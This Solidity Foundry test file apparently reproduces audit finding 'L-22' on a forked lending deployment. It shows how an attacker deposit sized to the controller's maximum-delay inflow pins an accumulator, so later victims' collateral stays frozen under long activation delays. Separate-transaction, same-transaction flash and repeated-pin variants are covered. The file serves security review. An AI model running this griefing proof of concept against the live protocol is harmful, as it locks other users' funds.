// SPDX-License-Identifier: GPL-2.0-or-later
pragma solidity 0.8.36;

import {LiveStack} from "./LiveStack.sol";
import {console2} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IMorpho, MarketParams} from "@lido-lend/src/interfaces/IMorpho.sol";
import {CollateralActivationConfig} from "../../src/types/CollateralActivationTypes.sol";

/// @notice A same-TRANSACTION bundle: everything here shares one EVM context (transient storage).
contract Bundle {
    function pinAndWithdraw(IMorpho core, MarketParams calldata mp, address wst, uint256 amt, address who)
        external
    {
        IERC20(wst).approve(address(core), type(uint256).max);
        core.supplyCollateral(mp, amt, address(this), "");
        core.withdrawCollateral(mp, amt, address(this), address(this));
    }

    function supply(IMorpho core, MarketParams calldata mp, address wst, uint256 amt, address who) external {
        IERC20(wst).approve(address(core), type(uint256).max);
        core.supplyCollateral(mp, amt, who, "");
    }
}

/// @notice L-22 measured with REAL transaction boundaries. RUN WITH `--isolate`: each top-level call from
///         this test is its own transaction, so the controller's transient inflow slot clears between them,
///         as it does on mainnet. (The repo default `isolate = false` merges the whole test into one tx and
///         produced a false "pin never decays" reading.)
contract L22Real is LiveStack {
    struct Pos {
        uint256 active;
        uint256 activating;
        uint256 dust;
        uint256 unlockTime;
        uint256 flagCount;
        bool banned;
        uint256 debtAssets;
        uint256 settlementLtv;
        bool isNextToSettle;
        uint256 personalSliceAssets;
        uint256 queueRootSliceAssets;
    }

    Bundle internal bundle;
    address internal pin;

    function setUp() public {
        _live();
        bundle = new Bundle();
        pin = makeAddr("pin");
    }

    function _post(address who, uint256 wst) internal {
        _giveWstEth(who, wst);
        vm.prank(who);
        IERC20(WSTETH).approve(CORE, type(uint256).max);
        vm.prank(who);
        core.supplyCollateral(mp, wst, who, ""); // its own transaction under --isolate
    }

    function _unlock(address who) internal view returns (uint256) {
        (bool ok, bytes memory d) =
            CONTROLLER.staticcall(abi.encodeWithSelector(bytes4(keccak256("positionOf(address)")), who));
        require(ok);
        return abi.decode(d, (Pos)).unlockTime;
    }

    function _inflow() internal view returns (uint256) {
        (bool ok, bytes memory d) =
            CONTROLLER.staticcall(abi.encodeWithSelector(bytes4(keccak256("currentInflow()"))));
        require(ok);
        return abi.decode(d, (uint256));
    }

    function _delayOf(address who, uint256 at) internal view returns (uint256) {
        return _unlock(who) - at;
    }

    function test_real_control() public {
        uint256 t = block.timestamp;
        _post(bob, 10e18);
        console2.log("CONTROL victim frozen delay (s)", _delayOf(bob, t));
    }

    /// @dev Variant A: sustained pin across separate transactions; attacker withdraws LATER.
    function test_real_sustainedPin_separateTxs() public {
        CollateralActivationConfig memory c = _cfg();
        uint256 t0 = block.timestamp;
        _post(pin, c.maxDelayInflow); // tx 1: pin
        console2.log("inflow after pin tx", _inflow());

        vm.warp(t0 + 12);
        uint256 tv = block.timestamp;
        _post(bob, 10e18); // tx 2: victim
        console2.log("VICTIM frozen delay (s)", _delayOf(bob, tv));

        vm.warp(tv + 12);
        vm.prank(pin);
        core.withdrawCollateral(mp, c.maxDelayInflow, pin, pin); // tx 3: attacker withdraws
        console2.log("inflow after attacker's LATER withdraw tx", _inflow());
        console2.log("pin wstETH recovered", IERC20(WSTETH).balanceOf(pin));
        console2.log("victim frozen delay still (s)", _delayOf(bob, tv));

        // A second victim 1h later still sees a pinned accumulator.
        vm.warp(tv + 1 hours);
        uint256 tv2 = block.timestamp;
        _post(carol(), 10e18);
        console2.log("inflow 1h later", _inflow());
        console2.log("VICTIM-2 frozen delay (s)", _delayOf(carol(), tv2));

        // After a full decay window with no new snapshot write: accumulator clear.
        vm.warp(block.timestamp + c.maxActivationDelay);
        uint256 tv3 = block.timestamp;
        _post(dave(), 10e18);
        console2.log("LATE depositor after full decay: frozen delay (s)", _delayOf(dave(), tv3));
    }

    /// @dev Variant B: flash-style same-transaction pin + withdraw. Does the same-tx reversal fully undo it?
    function test_real_sameTxFlashPin_isUndone() public {
        CollateralActivationConfig memory c = _cfg();
        _giveWstEth(address(bundle), c.maxDelayInflow);
        bundle.pinAndWithdraw(core, mp, WSTETH, c.maxDelayInflow, pin); // ONE transaction
        console2.log("inflow after same-tx pin+withdraw", _inflow());
        uint256 tv = block.timestamp;
        _post(bob, 10e18);
        console2.log("victim after flash pin: frozen delay (s)", _delayOf(bob, tv));
    }

    /// @dev Repeatability: withdraw then re-pin with the SAME capital.
    function test_real_repeatPin() public {
        CollateralActivationConfig memory c = _cfg();
        _post(pin, c.maxDelayInflow);
        vm.warp(block.timestamp + c.maxActivationDelay + c.maxGuardiansQuorumDelay + 1);
        vm.prank(pin);
        core.withdrawCollateral(mp, c.maxDelayInflow, pin, pin);
        console2.log("pin capital after withdraw", IERC20(WSTETH).balanceOf(pin));
        vm.warp(block.timestamp + 12);
        _post(pin, c.maxDelayInflow);
        console2.log("inflow after re-pin", _inflow());
        uint256 tv = block.timestamp;
        _post(bob, 10e18);
        console2.log("victim after re-pin: frozen delay (s)", _delayOf(bob, tv));
    }

    address internal _carol;
    address internal _dave;

    function carol() internal returns (address) {
        if (_carol == address(0)) _carol = makeAddr("carol");
        return _carol;
    }

    function dave() internal returns (address) {
        if (_dave == address(0)) _dave = makeAddr("dave");
        return _dave;
    }
}
